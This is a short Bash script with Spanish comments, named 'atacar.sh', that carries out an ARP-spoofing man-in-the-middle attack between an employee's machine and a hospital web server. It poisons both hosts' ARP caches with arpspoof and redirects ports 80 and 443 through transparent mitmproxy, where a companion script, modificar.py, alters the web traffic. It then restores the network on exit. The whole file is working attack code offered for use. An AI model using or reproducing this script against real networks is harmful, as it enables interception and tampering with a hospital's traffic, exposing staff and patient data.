#!/bin/bash
# Te pone en medio de dos equipos y pasa su tráfico web por modificar.py. Ya está hecho: léelo.
#
#   bash atacar.sh empleado web.hospital-valdesol.example
#
# Para terminar, Ctrl+C. Entonces deja la red como estaba.

empleado=$(getent ahostsv4 "$1" | head -1 | cut -d' ' -f1)
web=$(getent ahostsv4 "$2" | head -1 | cut -d' ' -f1)

if [ -z "$empleado" ] || [ -z "$web" ]; then
    echo "No encuentro esos equipos. Uso: bash atacar.sh empleado web.hospital-valdesol.example"
    exit 1
fi

# Lo que llegue a los puertos 80 y 443 pasa por mitmproxy, que escucha en el 8080.
iptables -t nat -A PREROUTING -p tcp -m multiport --dports 80,443 -j REDIRECT --to-port 8080

# Olvida las direcciones que recordaba, por si alguna ha cambiado.
ip neigh flush dev eth0

# Le dice al empleado que la web eres tú, y a la web que el empleado eres tú.
arpspoof -i eth0 -t "$empleado" "$web" > /dev/null 2>&1 &
arpspoof -i eth0 -t "$web" "$empleado" > /dev/null 2>&1 &

mitmdump --quiet --mode transparent --listen-port 8080 -s modificar.py

pkill arpspoof
iptables -t nat -F PREROUTING
wait
